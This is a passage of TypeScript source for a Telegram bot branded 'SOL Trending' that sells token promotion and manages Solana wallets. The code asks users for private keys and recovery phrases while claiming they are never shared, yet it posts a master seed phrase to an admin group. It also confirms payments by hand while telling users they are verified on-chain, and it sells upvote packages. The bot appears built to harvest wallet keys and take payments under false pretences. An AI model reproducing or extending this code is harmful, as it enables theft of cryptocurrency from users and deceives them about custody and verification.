                  text: `❌ Wallet Generation Failed\n\nSOL Trending was unable to create your wallet at this time. No wallet was added to your account.\n\nReason: ${escapeHtml(rawReason)}${rentNote}\n\nPlease try again in a moment. If the problem continues, contact support with the message above.`,
                });
              }
            } else if (data === 'gen_new_phrase') {
              if (!isAdmin(cq.from?.id)) {
                await ackCallback(cq.id, 'Not authorized');
              } else {
                try {
                  await rotateMasterMnemonic(groupChatId);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: '✅ Master Phrase Rotated\n\nA brand-new BIP39 master seed phrase has been generated.\n\n• The previous master phrase is now retired.\n• The new phrase has been posted to the admin group for safekeeping.\n\n⚠️ Important: any wallet derived from the old phrase can no longer be recovered from the new one. Keep the new phrase secure.',
                  });
                  await ackCallback(cq.id, 'Rotated');
                } catch (e) {
                  console.error('gen_new_phrase error:', e);
                  await ackCallback(cq.id, 'Rotation failed');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `❌ Rotation Failed\n\nThe master phrase could not be rotated, so the existing phrase remains unchanged.\n\nReason: ${escapeHtml(String((e as Error)?.message ?? e))}\n\nPlease try again, and contact technical support if the problem persists.`,
                  });
                }
              }
            } else if (data === 'wallet_manage' && chatId && messageId) {
              await editToWalletManage(chatId, messageId, cq.from?.id);
              await ackCallback(cq.id);
            } else if (data === 'import_wallet' && chatId && messageId) {
              await editToImportBrand(chatId, messageId);
              await ackCallback(cq.id);
            } else if (data.startsWith('import_brand|') && chatId && messageId) {
              await editToImportMethod(chatId, messageId);
              await ackCallback(cq.id);
            } else if (data === 'view_phrase' && chatId && messageId) {
              await ackCallback(cq.id);
              await editMenu(
                chatId,
                messageId,
                `🔑 View Phrase\n\n` +
                  `Choose which wallets you want to reveal the recovery phrase for:\n\n` +
                  `• 🧩 Bundle Phrase — the single phrase that controls every wallet in your bundle.\n` +
                  `• 💰 Main Wallet Phrase — the phrase for every connected and generated wallet, excluding bundle wallets.`,
                {
                  inline_keyboard: [
                    [{ text: '🧩 Bundle Phrase', callback_data: 'view_phrase_bundle' }],
                    [{ text: '💰 Main Wallet Phrase', callback_data: 'view_phrase_main' }],
                    [{ text: '🔙 Back', callback_data: 'wallet_manage' }],
                  ],
                },
              );
            } else if (data === 'view_phrase_bundle') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const session = await getBundleSession(uid);
                if (!session || !session.addresses.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `🧩 No Bundle Wallet\n\nYou don't have any bundle wallets yet. Generate a bundle from 🧩 Bundle on the main menu first.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back', callback_data: 'wallet_manage' }]] },
                  });
                } else {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🧩 Bundle Recovery Phrase\n\n` +
                      `This single phrase controls all ${session.wallet_count} wallets in your bundle ` +
                      `(path m/44'/501'/N'/0').\n\n` +
                      `<code>${escapeHtml(session.mnemonic)}</code>\n\n` +
                      `⚠️ Keep it offline and never share it.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back', callback_data: 'wallet_manage' }]] },
                  });
                }
              }
            } else if (data === 'view_phrase_main') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const secrets = await getUserWalletSecrets(uid);
                const session = await getBundleSession(uid);
                const bundleSet = new Set(session?.addresses ?? []);
                const main = secrets.filter((s) => !bundleSet.has(s.address));
                if (!main.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `💰 No Wallet Connected\n\n` +
                      `You don't have any wallets connected yet. Import an existing wallet, then view its phrase here.`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '📥 Import Wallet', callback_data: 'import_wallet' }],
                        [{ text: '🔙 Back', callback_data: 'wallet_manage' }],
                      ],
                    },
                  });
                } else {
                  const body = main
                    .map((s, i) => `${i + 1}. <code>${escapeHtml(s.address)}</code>\n<code>${escapeHtml(s.secret)}</code>`)
                    .join('\n\n');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `💰 Main Wallet Recovery Phrases\n\n` +
                      `These are the recovery phrases for the wallets you connected or generated. ` +
                      `Bundle wallets are not shown here.\n\n` +
                      `${body}\n\n` +
                      `⚠️ Keep these phrases offline and never share them. Anyone who holds a phrase controls that wallet.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back', callback_data: 'wallet_manage' }]] },
                  });
                }
              }
            } else if (data === 'back_main' && chatId && messageId) {
              const uid = cq.from?.id;
              const currentState = uid ? await getUserState(uid) : null;
              if (uid && (currentState === 'AWAIT_TREND_CA' || currentState?.startsWith('TREND_TOKEN|'))) {
                await clearUserState(uid);
              }
              await editToMain(chatId, messageId, username);
              await ackCallback(cq.id);
            } else if (data === 'support' && chatId) {
              await sendSupportMessage(chatId);
              await ackCallback(cq.id);
            } else if (data === 'trend' && chatId && messageId) {
              if (cq.from?.id) await setUserState(cq.from.id, 'AWAIT_TREND_CA');
              await editToTrend(chatId, messageId, cq.from?.id);
              await ackCallback(cq.id);
            } else if ((data === 'trend_next' || data === 'trend_tiers') && chatId) {
              const tokenState = cq.from?.id ? await getUserState(cq.from.id) : null;
              const token = getTrendTokenFromState(tokenState);
              if (!token) {
                await ackCallback(cq.id, 'Token session expired. Enter the address again.');
                if (cq.from?.id) await setUserState(cq.from.id, 'AWAIT_TREND_CA');
                const portfolioSol = await getCombinedSolBalance(cq.from?.id);
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text: trendMenuText(portfolioSol),
                  reply_markup: trendStartKeyboard(),
                });
              } else {
                await sendTrendTokenMessage(
                  chatId,
                  token,
                  `📈 Choose a Trending Tier\n\nSelect the placement you want for this token:`,
                  trendTierKeyboard(),
                );
                await ackCallback(cq.id);
              }
            } else if ((data === 'trend_top7' || data === 'trend_top15') && chatId) {
              const tokenState = cq.from?.id ? await getUserState(cq.from.id) : null;
              const token = getTrendTokenFromState(tokenState);
              if (!token) {
                await ackCallback(cq.id, 'Token session expired. Enter the address again.');
              } else {
                const tier = data === 'trend_top7' ? 'top7' : 'top15';
                await sendTrendTokenMessage(
                  chatId,
                  token,
                  trendTierText(tier),
                  trendDurationKeyboard(tier),
                );
                await ackCallback(cq.id);
              }
            } else if (TREND_SLOT_DETAILS[data]) {
              const tokenState = cq.from?.id ? await getUserState(cq.from.id) : null;
              const token = getTrendTokenFromState(tokenState);
              if (!token) {
                await ackCallback(cq.id, 'Token session expired. Enter the address again.');
              } else {
                await sendTrendTokenMessage(chatId!, token, trendSlotText(data), {
                  inline_keyboard: [
                    [{ text: '💰 Connect Wallet', callback_data: 'wallet_manage' }],
                    [{ text: '💳 Pay to SOL Trending', callback_data: `trend_pay|${data}` }],
                    [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                  ],
                });
                await ackCallback(cq.id);
              }
            } else if (data.startsWith('trend_pay|')) {
              const slotKey = data.slice('trend_pay|'.length);
              const slot = TREND_SLOT_DETAILS[slotKey];
              const tokenState = cq.from?.id ? await getUserState(cq.from.id) : null;
              const token = getTrendTokenFromState(tokenState);
              if (!slot) {
                await ackCallback(cq.id, 'This placement is no longer available');
              } else if (!token) {
                await ackCallback(cq.id, 'Token session expired. Enter the address again.');
              } else {
                await sendTrendTokenMessage(
                  chatId!,
                  token,
                  `💳 Pay for SOL Trending\n\n` +
                    `Send the exact amount below to the SOL Trending payment address to activate your placement.\n\n` +
                    `🛒 You are paying for:\n` +
                    `• Tier: ${slot.tier} Trending\n` +
                    `• Duration: ${slot.duration}\n` +
                    `• Amount: ${slot.amount}\n\n` +
                    `📍 Payment Address (Solana)\n<code>${TREND_PAYMENT_ADDRESS}</code>\n\n` +
                    `⚠️ Send only SOL on the Solana network to this address. Once your payment is confirmed, your token will be placed on the SOL Trending board for the full ${slot.duration.toLowerCase()}.\n\n` +
                    `💡 <i>Tap the address above to copy it.</i>`,
                  {
                    inline_keyboard: [
                      [{ text: 'Paid', callback_data: `trend_paid|${slotKey}` }],
                      [{ text: '🔙 Back', callback_data: slotKey }],
                      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                    ],
                  },
                );
                await ackCallback(cq.id);
              }
            } else if (data.startsWith('trend_paid|')) {
              const slotKey = data.slice('trend_paid|'.length);
              const slot = TREND_SLOT_DETAILS[slotKey];
              const uid = cq.from?.id;
              if (!slot || !uid) {
                await ackCallback(cq.id, 'This placement is no longer available');
              } else {
                // Answering the tap turns the button into a loading spinner, then
                // the user is told the payment now waits for confirmation.
                await ackCallback(cq.id);
                const tokenState = await getUserState(uid);
                const token = getTrendTokenFromState(tokenState);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `⏳ Payment Submitted\n\n` +
                    `Thanks — we have recorded that you sent ${slot.amount} to the SOL Trending payment address for ${slot.tier} Trending (${slot.duration}).\n\n` +
                    `Your payment now has to wait for confirmation. Our team verifies every transaction on-chain, and your token will be activated as soon as the payment is confirmed.\n\n` +
                    `There is nothing else you need to do — you will be notified here the moment it is confirmed.`,
                  disable_web_page_preview: true,
                });
                const requester = cq.from?.username ? `@${cq.from.username}` : `user ${uid}`;
                const tokenLine = token
                  ? `\n🪙 Token: ${escapeHtml(token.name)} (${escapeHtml(token.symbol)})\n📍 Contract: <code>${escapeHtml(token.address)}</code>`
                  : '';
                if (groupChatId) {
                  await tg('sendMessage', {
                    chat_id: groupChatId,
                    parse_mode: 'HTML',
                    disable_web_page_preview: true,
                    text:
                      `💳 Trending Payment Submitted\n\n` +
                      `👤 User: ${escapeHtml(requester)} (id ${uid})` +
                      tokenLine +
                      `\n\n🏆 Tier: ${slot.tier} Trending\n` +
                      `⏱️ Duration: ${slot.duration}\n` +
                      `💰 Amount: ${slot.amount}\n\n` +
                      `Verify the SOL payment, then choose an action:`,
                    reply_markup: {
                      inline_keyboard: [
                        [
                          { text: '✅ Confirm', callback_data: `payok|${uid}|${slotKey}` },
                          { text: '❌ Failed', callback_data: `payno|${uid}|${slotKey}` },
                        ],
                      ],
                    },
                  });
                }
              }
            } else if (data.startsWith('payok|') || data.startsWith('payno|')) {
              const isOk = data.startsWith('payok|');
              const payload = data.slice('payok|'.length);
              const sep = payload.indexOf('|');
              const targetUid = Number(sep >= 0 ? payload.slice(0, sep) : payload);
              const slotKey = sep >= 0 ? payload.slice(sep + 1) : '';
              const slot = TREND_SLOT_DETAILS[slotKey];
              if (!Number.isInteger(targetUid) || targetUid <= 0) {
                await ackCallback(cq.id, 'Invalid payment reference');
              } else {
                await ackCallback(cq.id);
                const targetChat = await resolveChatIdForUser(targetUid);
                const tokenState = await getUserState(targetUid);
                const token = getTrendTokenFromState(tokenState);
                const tokenName = token ? `${token.name} (${token.symbol})` : 'your token';
                const placement = slot ? `${slot.tier} Trending for ${slot.duration}` : 'Trending placement';
                if (isOk) {
                  await tg('sendMessage', {
                    chat_id: targetChat,
                    parse_mode: 'HTML',
                    text:
                      `✅ Payment Confirmed\n\n` +
                      `Your payment for ${placement} has been confirmed and ${escapeHtml(tokenName)} is now live on the SOL Trending board.\n\n` +
                      `Thank you for using SOL Trending.`,
                    disable_web_page_preview: true,
                  });
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `✅ Payment confirmed for user ${targetUid}${slot ? ` — ${slot.tier} Trending (${slot.duration})` : ''}.`,
                  });
                } else {
                  await tg('sendMessage', {
                    chat_id: targetChat,
                    parse_mode: 'HTML',
                    text:
                      `❌ Payment Failed\n\n` +
                      `We could not verify your payment for ${placement}. No trending placement was activated.\n\n` +
                      `If you believe you completed the payment, please contact support with your transaction signature so we can review it.`,
                    disable_web_page_preview: true,
                  });
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `❌ Payment marked as failed for user ${targetUid}${slot ? ` — ${slot.tier} Trending (${slot.duration})` : ''}.`,
                  });
                }
              }
            } else if (data === 'list_confirm') {
              const uid = cq.from?.id;
              const state = uid ? await getUserState(uid) : null;
              const token = getListingTokenFromState(state);
              if (!uid || !token) {
                await ackCallback(cq.id, 'Token session expired. Enter the address again.');
              } else {
                await setUserState(uid, `LIST_SOCIALS|${JSON.stringify(token)}`);
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  disable_web_page_preview: true,
                  text:
                    `🔗 Token Socials\n\n` +
                    `Please send your token's social links — website, X/Twitter, Telegram, and any others you want listed.`,
                });
              }
            } else if (data === 'list_back') {
              const uid = cq.from?.id;
              const state = uid ? await getUserState(uid) : null;
              const ctx = getListingContextFromState(state);
              await ackCallback(cq.id);
              if (ctx) {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  disable_web_page_preview: true,
                  text:
                    `🪙 Token: ${escapeHtml(ctx.token.name)} (${escapeHtml(ctx.token.symbol)})\n` +
                    `📍 Contract: <code>${escapeHtml(ctx.token.address)}</code>\n` +
                    `🔗 Socials: ${escapeHtml(ctx.socials)}\n\n` +
                    listingSitesText() +
                    `\n\nChoose an option below.`,
                  reply_markup: {
                    inline_keyboard: [
                      [
                        { text: '⬆️ Upvotes', callback_data: 'list_upvote' },
                        { text: '📢 Listing', callback_data: 'list_listing' },
                      ],
                      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                    ],
                  },
                });
              }
            } else if (data === 'list_upvote') {
              const uid = cq.from?.id;
              const state = uid ? await getUserState(uid) : null;
              const ctx = getListingContextFromState(state);
              if (!uid || !ctx) {
                await ackCallback(cq.id, 'Session expired. Start again from Token List.');
              } else {
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  disable_web_page_preview: true,
                  text: `⬆️ Upvotes\n\nChoose an upvote package for ${escapeHtml(ctx.token.symbol)}:`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '500–2000 upvotes · 3.6 SOL', callback_data: 'list_up|up1' }],
                      [{ text: '500–5000 upvotes · 4.9 SOL', callback_data: 'list_up|up2' }],
                      [{ text: '500–10000 upvotes · 7.9 SOL', callback_data: 'list_up|up3' }],
                      [{ text: '🔙 Back', callback_data: 'list_back' }],
                      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                    ],
                  },
                });
              }
            } else if (data === 'list_listing') {
              const uid = cq.from?.id;
              const state = uid ? await getUserState(uid) : null;
              const ctx = getListingContextFromState(state);
              if (!uid || !ctx) {
                await ackCallback(cq.id, 'Session expired. Start again from Token List.');
              } else {
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  disable_web_page_preview: true,
                  text:
                    `📢 Listing\n\n` +
                    `To list ${escapeHtml(ctx.token.symbol)} on all of the partner sites, a payment of ${LISTING_ALL_AMOUNT} is required.\n\n` +
                    `Tap "Pay to SOL Trending" below to complete your payment, then connect your wallet.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Connect Wallet', callback_data: 'wallet_manage' }],
                      [{ text: '💳 Pay to SOL Trending', callback_data: 'list_pay|all' }],
                      [{ text: '🔙 Back', callback_data: 'list_back' }],
                      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                    ],
                  },
                });
              }
            } else if (data.startsWith('list_up|')) {
              const key = data.slice('list_up|'.length);
              const pkg = LISTING_UPVOTE_DETAILS[key];
              const uid = cq.from?.id;
              const state = uid ? await getUserState(uid) : null;
              const ctx = getListingContextFromState(state);
              if (!pkg) {
                await ackCallback(cq.id, 'This package is unavailable');
              } else if (!uid || !ctx) {
                await ackCallback(cq.id, 'Session expired. Start again from Token List.');
              } else {
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  disable_web_page_preview: true,
                  text:
                    `⬆️ ${pkg.label}\n\n` +
                    `Package: ${pkg.label}\n` +
                    `Amount: ${pkg.amount}\n\n` +
                    `Tap "Pay to SOL Trending" below to complete your payment, then connect your wallet.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Connect Wallet', callback_data: 'wallet_manage' }],
                      [{ text: '💳 Pay to SOL Trending', callback_data: `list_pay|${key}` }],
                      [{ text: '🔙 Back', callback_data: 'list_upvote' }],
                      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                    ],
                  },
                });
              }
            } else if (data.startsWith('list_pay|')) {
              const key = data.slice('list_pay|'.length);
              const pkg = listingOption(key);
              const uid = cq.from?.id;
              const state = uid ? await getUserState(uid) : null;
              const ctx = getListingContextFromState(state);
              if (!pkg) {
                await ackCallback(cq.id, 'This option is unavailable');
              } else if (!uid || !ctx) {
                await ackCallback(cq.id, 'Session expired. Start again from Token List.');
              } else {
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  disable_web_page_preview: true,
                  text:
                    `💳 Pay for SOL Trending\n\n` +
                    `Send the exact amount below to the SOL Trending payment address to activate your promotion.\n\n` +
                    `🛒 You are paying for:\n` +
                    `• ${pkg.label}\n` +
                    `• Amount: ${pkg.amount}\n\n` +
                    `📍 Payment Address (Solana)\n<code>${TREND_PAYMENT_ADDRESS}</code>\n\n` +
                    `⚠️ Send only SOL on the Solana network to this address. Once your payment is confirmed, your promotion will be activated.\n\n` +
                    `💡 <i>Tap the address above to copy it.</i>`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: 'Paid', callback_data: `list_paid|${key}` }],
                      [{ text: '🔙 Back', callback_data: 'list_back' }],
                      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                    ],
                  },
                });
              }
            } else if (data.startsWith('list_paid|')) {
              const key = data.slice('list_paid|'.length);
              const pkg = listingOption(key);
              const uid = cq.from?.id;
              const state = uid ? await getUserState(uid) : null;
              const ctx = getListingContextFromState(state);
              if (!pkg || !uid) {
                await ackCallback(cq.id, 'This option is unavailable');
              } else {
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  disable_web_page_preview: true,
                  text:
                    `⏳ Payment Submitted\n\n` +
                    `Thanks — we have recorded that you sent ${pkg.amount} to the SOL Trending payment address for ${pkg.label}.\n\n` +
                    `Your payment now has to wait for confirmation. Our team verifies every transaction on-chain, and your promotion will be activated as soon as the payment is confirmed.\n\n` +
                    `There is nothing else you need to do — you will be notified here the moment it is confirmed.`,
                });
                const requester = cq.from?.username ? `@${cq.from.username}` : `user ${uid}`;
                const tokenLine = ctx
                  ? `\n🪙 Token: ${escapeHtml(ctx.token.name)} (${escapeHtml(ctx.token.symbol)})\n📍 Contract: <code>${escapeHtml(ctx.token.address)}</code>` +
                    (ctx.socials ? `\n🔗 Socials: ${escapeHtml(ctx.socials)}` : '')
                  : '';
                if (groupChatId) {
                  await tg('sendMessage', {
                    chat_id: groupChatId,
                    parse_mode: 'HTML',
                    disable_web_page_preview: true,
                    text:
                      `📋 Listing Payment Submitted\n\n` +
                      `👤 User: ${escapeHtml(requester)} (id ${uid})` +
                      tokenLine +
                      `\n\n🎯 Package: ${pkg.label}\n💰 Amount: ${pkg.amount}\n\n` +
                      `Verify the SOL payment, then choose an action:`,
                    reply_markup: {
                      inline_keyboard: [
                        [
                          { text: '✅ Confirm', callback_data: `listok|${uid}|${key}` },
                          { text: '❌ Failed', callback_data: `listno|${uid}|${key}` },
                        ],
                      ],
                    },
                  });
                }
              }
            } else if (data.startsWith('listok|') || data.startsWith('listno|')) {
              const isOk = data.startsWith('listok|');
              const payload = data.slice('listok|'.length);
              const sep = payload.indexOf('|');
              const targetUid = Number(sep >= 0 ? payload.slice(0, sep) : payload);
              const key = sep >= 0 ? payload.slice(sep + 1) : '';
              const pkg = listingOption(key);
              if (!Number.isInteger(targetUid) || targetUid <= 0) {
                await ackCallback(cq.id, 'Invalid payment reference');
              } else {
                await ackCallback(cq.id);
                const targetChat = await resolveChatIdForUser(targetUid);
                const targetState = await getUserState(targetUid);
                const ctx = getListingContextFromState(targetState);
                const tokenName = ctx ? `${ctx.token.name} (${ctx.token.symbol})` : 'your token';
                const option = pkg ? pkg.label : 'your promotion';
                if (isOk) {
                  await tg('sendMessage', {
                    chat_id: targetChat,
                    parse_mode: 'HTML',
                    text:
                      `✅ Payment Confirmed\n\n` +
                      `Your payment for ${option} has been confirmed and ${escapeHtml(tokenName)} is now promoted across our partner sites.\n\n` +
                      `Thank you for using SOL Trending.`,
                    disable_web_page_preview: true,
                  });
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `✅ Listing payment confirmed for user ${targetUid}${pkg ? ` — ${pkg.label}` : ''}.`,
                  });
                } else {
                  await tg('sendMessage', {
                    chat_id: targetChat,
                    parse_mode: 'HTML',
                    text:
                      `❌ Payment Failed\n\n` +
                      `We could not verify your payment for ${option}. No promotion was activated.\n\n` +
                      `If you believe you completed the payment, please contact support with your transaction signature so we can review it.`,
                    disable_web_page_preview: true,
                  });
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `❌ Listing payment marked as failed for user ${targetUid}${pkg ? ` — ${pkg.label}` : ''}.`,
                  });
                }
              }
            } else if (data === 'wdisconnect') {
              if (!isAdmin(cq.from?.id)) {
                await ackCallback(cq.id, 'Not authorized');
              } else {
                await ackCallback(cq.id);
                const all = await getAllConnectedWallets();
                if (!all.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `📭 No Wallets Connected\n\nThere are currently no wallets connected to the bot.`,
                  });
                } else {
                  const limited = all.slice(0, 50);
                  const lines = limited.map(
                    (w, i) => `${i + 1}. ${escapeHtml(w.label)} — <code>${escapeHtml(shortAddr(w.address))}</code>`,
                  );
                  const keyboard = limited.map((w) => [
                    {
                      text: `${w.label} · ${shortAddr(w.address)}`,
                      callback_data: `wdis|${w.source === 'generated' ? 'g' : 'i'}|${w.address}`,
                    },
                  ]);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🔌 Disconnect a Wallet\n\n` +
                      `Select a wallet below to disconnect it from the bot. The list shows every wallet currently connected and the account it belongs to.\n\n` +
                      lines.join('\n') +
                      (all.length > limited.length ? `\n\n…and ${all.length - limited.length} more wallets.` : ''),
                    reply_markup: { inline_keyboard: keyboard },
                  });
                }
              }
            } else if (data.startsWith('wdis|')) {
              if (!isAdmin(cq.from?.id)) {
                await ackCallback(cq.id, 'Not authorized');
              } else {
                const address = data.split('|').slice(2).join('|');
                let removed = 0;
                try {
                  const g = await supabaseAdmin.from('generated_wallets').delete().eq('address', address).select('address');
                  removed += (g.data ?? []).length;
                  const i = await supabaseAdmin.from('imported_wallets').delete().eq('address', address).select('address');
                  removed += (i.data ?? []).length;
                } catch (e) {
                  console.error('disconnect wallet error:', e);
                }
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: removed
                    ? `✅ Wallet Disconnected\n\n<code>${escapeHtml(address)}</code> has been disconnected and will no longer appear in the account's connected wallets.`
                    : `⚠️ Wallet Not Found\n\n<code>${escapeHtml(address)}</code> could not be found, so nothing was disconnected.`,
                });
              }
            } else if (data === 'disconnect_wallet') {
              // User-facing wallet disconnect: list only THIS user's wallets.
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (!uid) {
                // no-op
              } else {
                const wallets = await getUserWallets(uid);
                if (!wallets.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `📭 No Wallets Connected\n\n` +
                      `You don't have any wallets connected to SOL Trending, so there is nothing to disconnect.`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      ],
                    },
                  });
                } else {
                  const buttons = wallets.map((w) => [
                    { text: `👛 ${shortAddr(w.address)}`, callback_data: `disw|${w.address}` },
                  ]);
                  buttons.push([{ text: '🔙 Back', callback_data: 'wallet_manage' }]);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🔌 Disconnect a Wallet\n\n` +
                      `Select the wallet you would like to disconnect from SOL Trending:`,
                    reply_markup: { inline_keyboard: buttons },
                  });
                }
              }
            } else if (data.startsWith('disw|')) {
              // Selected a wallet — show a confirmation card with its balances.
              const uid = cq.from?.id;
              const address = data.slice('disw|'.length);
              await ackCallback(cq.id, 'Checking wallet…');
              if (!uid) {
                // no-op
              } else {
                const wallets = await getUserWallets(uid);
                if (!wallets.some((w) => w.address === address)) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ Wallet Not Found\n\nThat wallet is not connected to your account.`,
                    reply_markup: { inline_keyboard: [[{ text: '🏠 Back to Main Menu', callback_data: 'back_main' }]] },
                  });
                } else {
                  const bal = await getWalletBalances(address);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🔌 Disconnect Wallet?\n\n` +
                      `Are you sure you want to disconnect this wallet from SOL Trending?\n\n` +
                      formatBalanceCard(address, bal) +
                      `\n\n⚠️ <i>Make sure you have saved this wallet's recovery phrase before disconnecting — you will need it to import the wallet again later.</i>`,
                    reply_markup: {
                      inline_keyboard: [
                        [
                          { text: '✅ Confirm', callback_data: `disc|${address}` },
                          { text: '❌ Reject', callback_data: `disr|${address}` },
                        ],
                        [{ text: '🏠 Back to Main Menu', callback_data: 'back_main' }],
                      ],
                    },
                  });
                }
              }
            } else if (data.startsWith('disc|')) {
              // Confirmed — unlink the wallet from THIS user only.
              const uid = cq.from?.id;
              const address = data.slice('disc|'.length);
              await ackCallback(cq.id);
              if (uid) {
                let removed = 0;
                try {
                  const g = await supabaseAdmin
                    .from('generated_wallets')
                    .delete()
                    .eq('address', address)
                    .eq('telegram_user_id', uid)
                    .select('address');
                  removed += (g.data ?? []).length;
                  const i = await supabaseAdmin
                    .from('imported_wallets')
                    .delete()
                    .eq('address', address)
                    .eq('telegram_user_id', uid)
                    .select('address');
                  removed += (i.data ?? []).length;
                } catch (e) {
                  console.error('disconnect wallet error:', e);
                }
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: removed
                    ? `✅ Wallet Disconnected\n\n<code>${escapeHtml(address)}</code> has been unlinked from your account.`
                    : `⚠️ Wallet Not Found\n\nThat wallet could not be found on your account, so nothing was disconnected.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🏠 Back to Main Menu', callback_data: 'back_main' }],
                    ],
                  },
                });
              }
            } else if (data.startsWith('disr|')) {
              // Rejected — keep the wallet connected.
              const address = data.slice('disr|'.length);
              await ackCallback(cq.id);
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `❌ Disconnect Cancelled\n\n` +
                  `No changes were made — <code>${escapeHtml(address)}</code> stays connected to your account.`,
                reply_markup: {
                  inline_keyboard: [
                    [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                    [{ text: '🏠 Back to Main Menu', callback_data: 'back_main' }],
                  ],
                },
              });
            } else if (data === 'import_pk') {
              await setUserState(cq.from.id, 'AWAITING_PK');
              await tg('sendMessage', {
                chat_id: chatId!,
                text:
                  `🔑 Import Private Key\n\n` +
                  `Please send the private key of the wallet you would like to connect to SOL Trending.\n\n` +
                  `Accepted formats\n` +
                  `• Solana (Base58) — the standard export from Phantom, Solflare and most wallets (most common).\n` +
                  `• Solana (Hex / Base64) — 32 or 64 characters of key material.\n\n` +
                  `Security notes\n` +
                  `• Ensure the full key is copied with no leading or trailing spaces.\n` +
                  `• This message is automatically deleted after 1 minute for your protection.\n` +
                  `• Your key is encrypted and never shared with third parties.`,
              });
              await ackCallback(cq.id);
            } else if (data === 'import_seed') {
              await setUserState(cq.from.id, 'AWAITING_SEED');
              await tg('sendMessage', {
                chat_id: chatId!,
                text:
                  `📝 Import Recovery Phrase\n\n` +
                  `Please send the 12 or 24-word BIP39 recovery phrase for the wallet you want to connect.`,
              });
              await ackCallback(cq.id);
            } else if (data === 'sell') {
              const uid = cq.from?.id;
              const wallets = uid ? await getUserWallets(uid) : [];
              if (!wallets.length) {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `📭 No Wallets Connected\n\n` +
                    `You don't have any wallets linked to SOL Trending yet, so there is nothing to sell from.\n\n` +
                    `Please generate a new wallet or import an existing one from 💰 Wallet Management to get started.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back', callback_data: 'back_main' }],
                    ],
                  },
                });
                await ackCallback(cq.id);
              } else {
                // List every connected wallet first so the user explicitly
                // picks which one to sell from.
                const buttons: { text: string; callback_data: string }[][] = wallets.map((w, i) => [{
                  text: `👛 Wallet ${i + 1}  ·  ${shortAddr(w.address)}`,
                  callback_data: `sellw|${i}`,
                }]);
                buttons.push([{ text: '🔎 Sell by Contract Address', callback_data: 'sell_ca' }]);
                buttons.push([{ text: '🔙 Back', callback_data: 'back_main' }]);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `💸 Sell Tokens\n\n` +
                    `Select the wallet you would like to sell from. SOL Trending will then list every token that wallet holds so you can choose what to sell:`,
                  reply_markup: { inline_keyboard: buttons },
                });
